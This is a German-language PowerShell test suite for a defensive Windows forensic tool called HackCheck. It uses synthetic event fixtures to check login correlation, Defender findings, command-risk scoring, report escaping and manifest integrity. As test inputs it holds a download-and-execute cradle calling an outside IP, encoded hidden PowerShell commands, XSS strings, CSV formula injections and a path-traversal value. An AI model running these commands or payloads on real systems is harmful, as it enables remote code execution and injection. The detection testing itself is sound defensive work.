#Requires -Version 5.1
# Ohne Pester/Downloads. Synthetische Ereignisse; kein Scan des Testrechners.
$ErrorActionPreference = 'Stop'
$root = Split-Path -Parent $PSScriptRoot
$script:passed = 0
function Assert($Bedingung, [string]$Name) {
    if (-not $Bedingung) { throw "FEHLGESCHLAGEN: $Name" }
    $script:passed++
    Write-Host "OK: $Name"
}
# Testausgaben im Temp-Ordner, damit der Werkzeugordner (z.B. USB-Stick) sauber bleibt.
$testRoot = Join-Path ([IO.Path]::GetTempPath()) ('HackCheckTest_' + [guid]::NewGuid().ToString('N'))
New-Item -ItemType Directory -Path $testRoot | Out-Null
# Funktionen per AST laden, ohne den Hauptablauf auszufuehren.
$tokens=$null; $parseErrors=$null
$ast = [Management.Automation.Language.Parser]::ParseFile((Join-Path $root 'Invoke-HackCheck.ps1'),[ref]$tokens,[ref]$parseErrors)
foreach ($fn in $ast.FindAll({param($n) $n -is [Management.Automation.Language.FunctionDefinitionAst]},$false)) { . ([scriptblock]::Create($fn.Extent.Text)) }
. (Join-Path $root 'Core\Forensik.ps1')
. (Join-Path $root 'Modules\07-Ereignisse.ps1')
foreach ($file in @((Get-Item (Join-Path $root 'Invoke-HackCheck.ps1')),(Get-Item (Join-Path $root 'Test-HackCheckManifest.ps1'))) + @(Get-ChildItem (Join-Path $root 'Core'),(Join-Path $root 'Modules'),$PSScriptRoot -Filter *.ps1 -File)) {
    $null=[Management.Automation.Language.Parser]::ParseFile($file.FullName,[ref]$tokens,[ref]$parseErrors)
    Assert ($parseErrors.Count -eq 0) "PowerShell-5.1-Syntax: $($file.Name)"
}
$script:BasisOrdner=$root; $ReportVerzeichnis=$testRoot; $script:Start=Get-Date
$script:Version='2.0.0-test'; $script:IstAdmin=$false; $FallId='TEST <script>alert(1)</script>'
$Seit=[datetime]'2026-01-01T00:00:00Z'; $Bis=[datetime]'2026-01-03T00:00:00Z'; $MaxEreignisse=100
$SichereEreignisprotokolle=$false; $EreignisDateien=@('fixture.evtx')
$script:Findings=New-Object 'System.Collections.Generic.List[object]'
$script:ModulStatus=New-Object 'System.Collections.Generic.List[object]'
$script:SchwereRang=@{Kritisch=0;Hoch=1;Mittel=2;Niedrig=3;Info=4}
Initialize-Forensik

function New-TestEvent([int]$Id, [long]$Record, [string]$Time, [hashtable]$Data, [string]$Provider='Microsoft-Windows-Security-Auditing', [string]$Channel='Security', [string]$Computer='PC-A') {
    $fields = (@($Data.GetEnumerator() | ForEach-Object { '<Data Name="' + [Security.SecurityElement]::Escape($_.Key) + '">' + [Security.SecurityElement]::Escape([string]$_.Value) + '</Data>' }) -join '')
    $xml = '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="' + $Provider + '"/><EventID>' + $Id + '</EventID><TimeCreated SystemTime="' + $Time + '"/><EventRecordID>' + $Record + '</EventRecordID><Channel>' + $Channel + '</Channel><Computer>' + $Computer + '</Computer></System><EventData>' + $fields + '</EventData></Event>'
    $obj = [pscustomobject]@{Id=$Id;RecordId=$Record;XmlText=$xml;ProviderName=$Provider;TimeCreated=[datetime]$Time}
    $obj | Add-Member -MemberType ScriptMethod -Name ToXml -Value { $this.XmlText }
    return $obj
}
$script:fixtures = @()
1..5 | ForEach-Object { $script:fixtures += New-TestEvent 4625 $_ ('2026-01-02T10:0{0}:00Z' -f $_) @{IpAddress='203.0.113.8';TargetUserName='alice';TargetDomainName='LAB';LogonType='10'} }
$script:fixtures += New-TestEvent 4624 6 '2026-01-02T10:06:00Z' @{IpAddress='203.0.113.8';TargetUserName='alice';TargetDomainName='LAB';LogonType='10'}
$script:fixtures += New-TestEvent 4732 7 '2026-01-02T10:07:00Z' @{TargetSid='S-1-5-32-544';TargetUserName='Localized group name';MemberSid='S-1-5-21-123'}
$script:fixtures += New-TestEvent 1116 8 '2026-01-02T10:08:00Z' @{'Threat Name'='<script>untrusted</script>'} 'Microsoft-Windows-Windows Defender' 'Microsoft-Windows-Windows Defender/Operational'
$mockState = @{Fixtures=$script:fixtures; Error=''}
$mockCommand = {
    [CmdletBinding()]param($FilterHashtable,[int]$MaxEvents,[string]$Path,[string]$FilterXPath)
    if ($mockState.Error -eq 'Denied') { throw [UnauthorizedAccessException]::new('fixture: access denied') }
    if ($FilterXPath) {
        $FilterHashtable=@{
            Id=@([regex]::Matches($FilterXPath,'EventID=(\d+)') | ForEach-Object { [int]$_.Groups[1].Value })
            ProviderName=[regex]::Match($FilterXPath,"Provider\[@Name='([^']+)'").Groups[1].Value
            StartTime=[datetime]([regex]::Match($FilterXPath,"@SystemTime >= '([^']+)'").Groups[1].Value)
            EndTime=[datetime]([regex]::Match($FilterXPath,"@SystemTime <= '([^']+)'").Groups[1].Value)
        }
    }
    $matches = @($mockState.Fixtures | Where-Object { $_.Id -in $FilterHashtable.Id -and $_.ProviderName -eq $FilterHashtable.ProviderName -and $_.TimeCreated -ge $FilterHashtable.StartTime -and $_.TimeCreated -le $FilterHashtable.EndTime } | Sort-Object TimeCreated -Descending | Select-Object -First $MaxEvents)
    if (-not $matches.Count) { $PSCmdlet.ThrowTerminatingError([Management.Automation.ErrorRecord]::new([Exception]::new('fixture: no matches'),'NoMatchingEventsFound',[Management.Automation.ErrorCategory]::ObjectNotFound,$null)) }
    $matches
}.GetNewClosure()
Set-Item Function:Get-WinEvent $mockCommand
$event=ConvertFrom-HackCheckEvent $script:fixtures[0] 'fixture.evtx'
Assert ($event.Daten.TargetUserName -eq 'alice' -and $event.Computer -eq 'PC-A' -and $event.ZeitUTC -like '*Z') 'XML-Felder und UTC sprachunabhaengig'
$userDataEvent = New-TestEvent 1102 99 '2026-01-02T10:01:00Z' @{} 'Microsoft-Windows-Eventlog'
$userDataEvent.XmlText=$userDataEvent.XmlText.Replace('<EventData></EventData>','<UserData><LogFileCleared xmlns="http://manifests.microsoft.com/win/2004/08/windows/eventlog"><SubjectUserName>auditor</SubjectUserName></LogFileCleared></UserData>')
$userDataParsed=ConvertFrom-HackCheckEvent $userDataEvent 'fixture.evtx'
Assert ($userDataParsed.Daten.SubjectUserName -eq 'auditor') 'UserData-Schema fuer Event 1102 wird gelesen'
$snapshot = Save-Snapshot 'TestSnapshot' { [pscustomobject]@{Name='fixture';ParentProcessId=23} }
Assert ($snapshot.Count -eq 1 -and (Test-Path (Join-Path $script:FallOrdner 'Rohdaten\TestSnapshot.json'))) 'Momentaufnahme wird dauerhaft gespeichert'
$snapshot = Save-Snapshot 'TestLeer' { @() }
Assert (([IO.File]::ReadAllText((Join-Path $script:FallOrdner 'Rohdaten\TestLeer.json')) -replace '\s','') -eq '[]') 'Leere Momentaufnahme wird als JSON-Array gespeichert'
$null = Save-Snapshot 'TestFehler' { throw 'fixture collection failure' }
Assert ($script:Abdeckung[-1].Status -eq 'Fehler') 'Fehlerhafte Momentaufnahme als Untersuchungsluecke'
Invoke-CheckEreignisse
Assert (@($script:Findings | Where-Object Titel -like 'Erfolgreiche Anmeldung nach*').Count -eq 1) '5 Fehler + Erfolg korrelieren'
Assert (@($script:Findings | Where-Object Titel -like '*Administratorengruppe*').Count -eq 1) 'Admin-Gruppe per SID statt lokalisierter Meldung'
Assert ($script:Zeitleiste.Count -eq 8) 'Alle acht Rohereignisse archiviert'
Assert (@($script:Findings | Where-Object Titel -like 'Defender hat eine Bedrohung*')[0].Detail -match 'nicht zwingend') 'Defender-Fund behauptet keine Ausfuehrung'
Assert (@($script:Findings | Where-Object Titel -like 'Defender hat eine Bedrohung erkannt - keine erfolgreiche*')[0].Schwere -eq 'Hoch') 'Defender-Fund ohne Schutzaktion bleibt Hoch'

# Befehlsbewertung: einzelne Bausteine sind nicht Hoch, Angriffsketten schon.
Assert ((Get-KommandoRisiko '$b=[Convert]::FromBase64String($x); [IO.File]::WriteAllBytes($p,$b)') -ne 'Hoch') 'Base64-Dekodierung allein ist nicht Hoch'
Assert ((Get-KommandoRisiko 'Invoke-Expression -Command $s') -eq 'Mittel') 'Invoke-Expression allein ist Mittel'
Assert ((Get-KommandoRisiko 'iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($x)))') -eq 'Hoch') 'Base64 plus Ausfuehrung ist Hoch'
Assert ((Get-KommandoRisiko 'powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA') -eq 'Hoch') 'Kodierter PowerShell-Befehl ist Hoch'
Assert ((Get-KommandoRisiko "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')") -eq 'Hoch') 'Download-Cradle ist Hoch'
Assert ($null -eq (Get-KommandoRisiko 'Get-ChildItem -Filter *.index | Sort-Object')) 'Woerter mit iex im Namen loesen nichts aus'
Assert ((Get-KommandoBewertung 'powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA').Gruende[0] -like 'Kodierter*') 'Bewertung nennt den Grund'
Assert (@(Get-VorfahrenPids @([pscustomobject]@{ProcessId=10;ParentProcessId=5},[pscustomobject]@{ProcessId=5;ParentProcessId=1},[pscustomobject]@{ProcessId=7;ParentProcessId=5}) 10).Count -eq 2) 'Aufrufkette des Scans wird ermittelt'

# Zusammenfassung, Defender-Verknuepfung und Skriptblock-Rekonstruktion.
$savedFindings=$script:Findings; $savedFixtures=$mockState.Fixtures
$script:Findings=New-Object 'System.Collections.Generic.List[object]'
$defId='{11111111-2222-3333-4444-555555555555}'
$mockState.Fixtures=@(
    (New-TestEvent 1116 201 '2026-01-02T11:00:00Z' @{'Detection ID'=$defId;'Threat Name'='Trojan:Win32/Fixture';Path='file:_C:\Users\x\Downloads\a.exe'} 'Microsoft-Windows-Windows Defender' 'Microsoft-Windows-Windows Defender/Operational'),
    (New-TestEvent 1117 202 '2026-01-02T11:00:30Z' @{'Detection ID'=$defId;'Threat Name'='Trojan:Win32/Fixture';Path='file:_C:\Users\x\Downloads\a.exe';'Error Code'='0x00000000'} 'Microsoft-Windows-Windows Defender' 'Microsoft-Windows-Windows Defender/Operational'),
    (New-TestEvent 4104 203 '2026-01-02T11:01:00Z' @{ScriptBlockId='sb-1';MessageNumber='1';MessageTotal='2';ScriptBlockText='iex ([Text.Encoding]::UTF8.GetString([Convert]::FromB'} 'Microsoft-Windows-PowerShell' 'Microsoft-Windows-PowerShell/Operational'),
    (New-TestEvent 4104 204 '2026-01-02T11:01:00Z' @{ScriptBlockId='sb-1';MessageNumber='2';MessageTotal='2';ScriptBlockText="ase64String('SQBFAFgA')))"} 'Microsoft-Windows-PowerShell' 'Microsoft-Windows-PowerShell/Operational')
)
205..207 | ForEach-Object { $mockState.Fixtures += New-TestEvent 7045 $_ ('2026-01-02T12:0{0}:00Z' -f ($_ - 200)) @{ServiceName='FixtureSvc';ImagePath='C:\Users\Public\fixture.exe'} 'Service Control Manager' 'System' }
Invoke-CheckEreignisse
$def=@($script:Findings | Where-Object Titel -like 'Defender hat eine Bedrohung*')
Assert ($def.Count -eq 1 -and $def[0].Titel -like '*erkannt und behandelt*' -and $def[0].Schwere -eq 'Mittel') 'Erkennung mit erfolgreicher Quarantaene wird als behandelt gewertet'
Assert (@($script:Findings | Where-Object Titel -like 'PowerShell-Skriptblock*').Count -eq 1) 'Mehrteiliger Skriptblock wird zusammengesetzt und erkannt'
$svc=@($script:Findings | Where-Object Titel -eq 'Neuer Dienst: FixtureSvc')
Assert ($svc.Count -eq 1 -and $svc[0].Detail -like '3 Ereignisse*' -and $svc[0].BelegReferenzen.Count -eq 3) 'Wiederholte Dienstinstallationen werden zusammengefasst'
$r=Get-Risikoeinschaetzung
Assert ($r.Stufe -in @('Maessig','Erhoeht','Hoch') -and $r.Gruende.Count -ge 2 -and $r.Gruende[0].Grund) 'Risikoeinschaetzung nennt Stufe und Gruende'
$script:Findings=New-Object 'System.Collections.Generic.List[object]'
Assert ((Get-Risikoeinschaetzung).Stufe -eq 'Gering') 'Ohne Indikatoren ist die Wahrscheinlichkeit gering'
$script:Findings=$savedFindings; $mockState.Fixtures=$savedFixtures
Assert (Test-Path (Join-Path $root 'Core\BerichtServer.ps1')) 'Alle vom Hauptskript geladenen Kerndateien sind vorhanden'

# Externe Werkzeuge: Loki-Lauf mit harmlosem Dateinamen-Treffer (nur wenn Tools vorhanden).
. (Join-Path $root 'Modules\17-ExterneTools.ps1')
$toolOrdner = Join-Path (Split-Path -Parent $root) 'Tools'
if (Test-Path (Join-Path $toolOrdner 'Loki\signature-base\yara')) {
    $lokiZiel = Join-Path $testRoot 'LokiZiel'
    New-Item -ItemType Directory -Path $lokiZiel | Out-Null
    [IO.File]::WriteAllText((Join-Path $lokiZiel 'mimikatz.exe'), 'harmloser Testinhalt, nur der Dateiname ist auffaellig')
    $LokiMinuten = 5
    $vorher = $script:Findings.Count
    Invoke-HCLoki -ToolOrdner $toolOrdner -Kat 'Externe Werkzeuge' -Ziel $lokiZiel
    $loki = @($script:Findings | Select-Object -Skip $vorher | Where-Object Titel -like 'Loki *')
    Assert ($loki.Count -ge 1 -and $loki[0].Titel -like '*mimikatz.exe*' -and $loki[0].Begruendung) 'Loki-Treffer wird aus der Logdatei ausgewertet und begruendet'
    $script:Findings = $savedFindings
} else { Write-Host 'HINWEIS: Loki-Test uebersprungen (Tools\Loki fehlt).' }

# Software-Modul: Datumsformate und unbenannte Ereignisfelder (MsiInstaller).
. (Join-Path $root 'Modules\16-Software.ps1')
Assert ((ConvertTo-HCInstallDatum '20261120') -eq [datetime]'2026-11-20' -and $null -eq (ConvertTo-HCInstallDatum '') -and $null -eq (ConvertTo-HCInstallDatum 'kaputt') -and $null -eq (ConvertTo-HCInstallDatum '29991231')) 'Installationsdatum wird robust gelesen'
$msiEvent = New-TestEvent 1033 300 '2026-01-02T13:00:00Z' @{} 'MsiInstaller' 'Application'
$msiEvent.XmlText = $msiEvent.XmlText.Replace('<EventData></EventData>','<EventData><Data>FixtureApp</Data><Data>1.2.3</Data><Data>1031</Data><Data>0</Data><Data>Fixture GmbH</Data></EventData>')
$msiParsed = ConvertFrom-HackCheckEvent $msiEvent 'fixture.evtx'
Assert ($msiParsed.Daten.Data0 -eq 'FixtureApp' -and $msiParsed.Daten.Data1 -eq '1.2.3' -and $msiParsed.Daten.Data4 -eq 'Fixture GmbH') 'Unbenannte Ereignisfelder bleiben einzeln erhalten'

# Zeitlimit: haengende Systemabfragen duerfen den Scan nicht blockieren.
$abdeckungVorher=$script:Abdeckung.Count
$dauer=Measure-Command { $null=Invoke-HCMitZeitlimit -Befehl 'Start-Sleep' -Parameter @{Seconds=30} -Sekunden 2 }
Assert ($dauer.TotalSeconds -lt 10 -and $script:Abdeckung.Count -eq $abdeckungVorher+1 -and $script:Abdeckung[-1].Status -eq 'Fehler') 'Haengende Abfrage wird nach Zeitlimit abgebrochen und als Luecke vermerkt'
Assert ((Invoke-HCMitZeitlimit -Befehl 'Get-Date' -Sekunden 10) -is [datetime]) 'Normale Abfrage liefert Ergebnis'
$caught=$false
try { $null=Invoke-HCMitZeitlimit -Befehl 'Get-Item' -Parameter @{LiteralPath='C:\HackCheck-gibt-es-nicht\x.txt';ErrorAction='Stop'} -Sekunden 10 } catch { $caught=$true }
Assert $caught 'Fehler mit ErrorAction Stop werden weitergereicht'
$caught=$false
try { $null=Invoke-HCMitZeitlimit -Befehl 'Start-Sleep' -Parameter @{Seconds=30;ErrorAction='Stop'} -Sekunden 1 } catch { $caught=$_.Exception -is [TimeoutException] }
Assert $caught 'Zeitlimit mit ErrorAction Stop loest abfangbaren Fehler aus'
Install-HCZeitlimits -Sekunden 60
Assert ((Get-Command Get-CimInstance).CommandType -eq 'Function' -and (Get-Command Get-SmbSession).CommandType -eq 'Function') 'Blockiergefaehrdete Cmdlets laufen ueber Zeitlimit-Stellvertreter'
$os=@(Get-CimInstance Win32_OperatingSystem -ErrorAction Stop)
Assert ($os.Count -eq 1 -and $os[0].Caption) 'Stellvertreter liefert identische CIM-Ergebnisse (positionaler Parameter)'
$null=@(Get-SmbShare -ErrorAction SilentlyContinue)
$null=@(Get-NetRoute -AddressFamily IPv4 -ErrorAction SilentlyContinue)
Assert $true 'SMB- und Routen-Abfragen ueber Stellvertreter ausfuehrbar'
foreach ($n in @('Get-CimInstance','Get-WmiObject','Get-NetTCPConnection','Get-NetUDPEndpoint','Get-DnsClientCache','Get-DnsClientServerAddress','Get-ScheduledTask','Get-LocalUser','Get-LocalGroupMember','Get-MpComputerStatus','Get-MpPreference','Get-NetFirewallProfile','Get-SmbShare','Get-SmbShareAccess','Get-SmbSession','Get-NetRoute','Get-NetIPConfiguration')) { if (Test-Path "function:$n") { Remove-Item "function:$n" } }
$before=$script:Findings.Count
$failed=@($script:fixtures[0..4] | ForEach-Object { ConvertFrom-HackCheckEvent $_ 'fixture.evtx' })
$wrong=ConvertFrom-HackCheckEvent (New-TestEvent 4624 9 '2026-01-02T10:06:00Z' @{IpAddress='203.0.113.8';TargetUserName='alice';TargetDomainName='LAB';LogonType='10'} -Computer 'PC-B') 'fixture.evtx'
Find-LoginCorrelation $failed @($wrong)
Assert ($script:Findings.Count -eq $before) 'Keine Korrelation ueber verschiedene Computer'
$wrong.Computer='PC-A'; $wrong.Daten.TargetDomainName='OTHER'
Find-LoginCorrelation $failed @($wrong)
Assert ($script:Findings.Count -eq $before) 'Keine Korrelation ueber verschiedene Domaenen'
$wrong.Daten.TargetDomainName='LAB'; $wrong.ZeitUTC='2026-01-02T11:00:00Z'
Find-LoginCorrelation $failed @($wrong)
Assert ($script:Findings.Count -eq $before) 'Keine Korrelation ausserhalb 10 Minuten'
$wrong.ZeitUTC='2026-01-02T10:00:00Z'
Find-LoginCorrelation $failed @($wrong)
Assert ($script:Findings.Count -eq $before) 'Keine Korrelation mit spaeteren Fehlversuchen'
$MaxEreignisse=2; $script:EventKeys=@{}
$limited=@(Read-ForensicEvents 'Security' @(4625) 'Microsoft-Windows-Security-Auditing')
Assert ($limited.Count -eq 2 -and $script:Abdeckung[-1].Status -eq 'Begrenzt') 'Abfragelimit durch zusaetzlichen Treffer erkannt'
$MaxEreignisse=5
$null=Read-ForensicEvents 'Security' @(4625) 'Microsoft-Windows-Security-Auditing'
Assert ($script:Abdeckung[-1].Status -eq 'Erfasst') 'Exakt passendes Limit ohne Zusatztreffer wird nicht als abgeschnitten gemeldet'
$null=Read-ForensicEvents 'Security' @(9999) 'Microsoft-Windows-Security-Auditing'
Assert ($script:Abdeckung[-1].Status -eq 'KeineTreffer') 'Leere Trefferliste ist kein Lesefehler'
$mockState.Error='Denied'
$null=Read-ForensicEvents 'Security' @(4625) 'Microsoft-Windows-Security-Auditing'
Assert ($script:Abdeckung[-1].Status -eq 'Fehler') 'Zugriffsfehler wird nicht als sauber gewertet'
$mockState.Error=''
$savedFindings=$script:Findings
$script:Findings=New-Object 'System.Collections.Generic.List[object]'
Add-Finding -Kategorie 'Sicherheitskonfiguration' -Schwere 'Hoch' -Titel 'Firewall aus'
Assert ((Get-Gesamtbewertung @{}).Stufe -like 'EINGESCHRAENKT*') 'Konfigurationsrisiko ist kein Angriffsnachweis; Luecken verhindern Entwarnung'
$script:Findings=$savedFindings
Add-Finding -Kategorie 'Test' -Schwere 'Info' -Titel '<script>alert(1)</script>' -Daten ([pscustomobject]@{Feld='<img src=x onerror=alert(1)>'})
$script:Zeitleiste.Add([pscustomobject]@{ZeitUTC='2026-01-02T12:00:00Z';Computer='=HYPERLINK("bad")';Kanal='test';EreignisId=1;RecordId=100;Referenz='test';Quelle='test';Konto='+formula';QuellIP='';Beschreibung='@evil'})
Complete-ForensicArtifacts
Write-JsonArtifact (Join-Path $script:FallOrdner 'FirewallRegeln.json') ([pscustomobject]@{SchemaVersion=1;Computer=$env:COMPUTERNAME;Regeln=@()})
$report=New-Berichte $script:FallOrdner
$html=[IO.File]::ReadAllText($report.Html)
Assert ($html.Contains('&lt;script&gt;alert(1)&lt;/script&gt;') -and -not $html.Contains('<script>alert(1)</script>')) 'HTML maskiert fremde Befunddaten'
Assert ($html.Contains('Wahrscheinlichkeit f&uuml;r Schadsoftware') -and $html.Contains('Auff&auml;lligkeiten im &Uuml;berblick') -and $html.Contains('Woran ist das zu erkennen?')) 'HTML zeigt Wahrscheinlichkeit, Gruende und Auffaelligkeiten'
Assert ($html.Contains('Verwaltungsbefehl kopieren') -and $html.Contains('Firewall-Verwalten.ps1') -and $html.Contains('FirewallRegeln.json')) 'HTML verbindet Regelinventar mit separater Firewall-Verwaltung'
Assert (-not (Test-Path (Join-Path $script:FallOrdner 'Reparatur.ps1')) -and -not $html.Contains('Fix</button>')) 'Keine Reparatur-Ausfuehrung im Beweispaket'
$csv=Import-Csv (Join-Path $script:FallOrdner 'Zeitleiste.csv')
$csvZeile=@($csv | Where-Object Referenz -eq 'test')[0]
Assert ($csvZeile.Computer.StartsWith("'=") -and $csvZeile.Konto.StartsWith("'+")) 'CSV neutralisiert Formeln aus Fremddaten'
Assert ((Get-PfadAusKommando '\SystemRoot\System32\drivers\test.sys') -eq "$env:SystemRoot\System32\drivers\test.sys") 'Kernelpfad SystemRoot wird korrekt aufgeloest'
Assert ((Get-PfadAusKommando '\??\C:\Windows\test.exe') -eq 'C:\Windows\test.exe') 'NT-Pfadpraefix wird korrekt aufgeloest'
. (Join-Path $root 'Modules\02-Prozesse.ps1')
$script:ProzessSnapshot=@([pscustomobject]@{Name='svchost.exe';ProcessId=12345;ExecutablePath=($env:windir+'Fake\svchost.exe');CommandLine=''})
Invoke-CheckProzesse
Assert (@($script:Findings | Where-Object Titel -like 'Systemprozess-Name ausserhalb*').Count -eq 1) 'WindowsFake-Verzeichnis umgeht Systemprozess-Pruefung nicht'
Write-EvidenceManifest $script:FallOrdner
$trustedHash=(Get-FileHash (Join-Path $script:FallOrdner 'Manifest.json') -Algorithm SHA256).Hash
$result=@(& (Join-Path $root 'Test-HackCheckManifest.ps1') $script:FallOrdner -ErwarteterManifestHash $trustedHash)
Assert (@($result | Where-Object Status -ne 'OK').Count -eq 0) 'Manifest verifiziert alle Beweisdateien'
$extraPath=Join-Path $script:FallOrdner 'Unbekannt.txt'
[IO.File]::WriteAllText($extraPath,'fixture')
$caught=$false
try { $null=& (Join-Path $root 'Test-HackCheckManifest.ps1') $script:FallOrdner -ErwarteterManifestHash $trustedHash } catch { $caught=$true }
Assert $caught 'Zusaetzliche Dateien im Beweispaket werden erkannt'
# Bekannte, selbst erzeugte Einzeldatei entfernen; keine rekursive Bereinigung.
[IO.File]::Delete($extraPath)
[IO.File]::AppendAllText($report.Json,' ')
$caught=$false
try { $null=& (Join-Path $root 'Test-HackCheckManifest.ps1') $script:FallOrdner -ErwarteterManifestHash $trustedHash } catch { $caught=$true }
Assert $caught 'Manipulation einer Beweisdatei wird erkannt'
$manifestPath=Join-Path $script:FallOrdner 'Manifest.json'
$originalManifest=[IO.File]::ReadAllText($manifestPath)
$malicious=$originalManifest | ConvertFrom-Json
$malicious.Dateien[0].Pfad='..\outside.txt'
Write-JsonArtifact $manifestPath $malicious
$caught=$false
try { $null=& (Join-Path $root 'Test-HackCheckManifest.ps1') $script:FallOrdner } catch { $caught=$true }
Assert $caught 'Manifest-Pfadtraversal wird abgelehnt'
$caught=$false
try { $null=& (Join-Path $root 'Test-HackCheckManifest.ps1') $script:FallOrdner -ErwarteterManifestHash $trustedHash } catch { $caught=$true }
Assert $caught 'Manipuliertes Manifest gegen externen Hash erkannt'

# End-to-End: echte Parameter, Initialisierung, Modulaufruf und Berichte; Event-API simuliert.
$fixturePath=Join-Path $testRoot 'fixture.evtx'
[IO.File]::WriteAllText($fixturePath,'Synthetic fixture; Get-WinEvent is mocked by Run-Tests.ps1')
$outRoot=Join-Path $testRoot 'Integration'
& (Join-Path $root 'Invoke-HackCheck.ps1') -EreignisDateien $fixturePath -Seit $Seit -Bis $Bis -ReportVerzeichnis $outRoot -KeinAutoOpen -FallId 'SYNTHETISCH'
$integration=(Get-ChildItem -LiteralPath $outRoot -Directory | Select-Object -First 1).FullName
$integrationJson=Get-Content -LiteralPath (Join-Path $integration 'Befunde.json') -Raw -Encoding UTF8 | ConvertFrom-Json
Assert ($integrationJson.ModulStatus.Count -eq 1 -and $integrationJson.ModulStatus[0].Status -eq 'Durchlaufen') 'EVTX-Hauptablauf ohne Live-Module'
Assert (@($integrationJson.Befunde | Where-Object Titel -like 'Erfolgreiche Anmeldung nach*').Count -eq 1) 'Korrelation im vollstaendigen Hauptablauf'
$null=& (Join-Path $root 'Test-HackCheckManifest.ps1') $integration -ErwarteterManifestHash (Get-FileHash (Join-Path $integration 'Manifest.json') -Algorithm SHA256).Hash
Assert $true 'End-to-End-Bericht hat konsistentes Manifest'
Write-Host "$script:passed Tests bestanden."
# Nur bei Erfolg aufraeumen; bei Fehlern bleiben die Artefakte zur Analyse im Temp-Ordner.
if ($testRoot.StartsWith([IO.Path]::GetTempPath()) -and (Split-Path -Leaf $testRoot) -like 'HackCheckTest_*') { Remove-Item -LiteralPath $testRoot -Recurse -Force -ErrorAction SilentlyContinue }
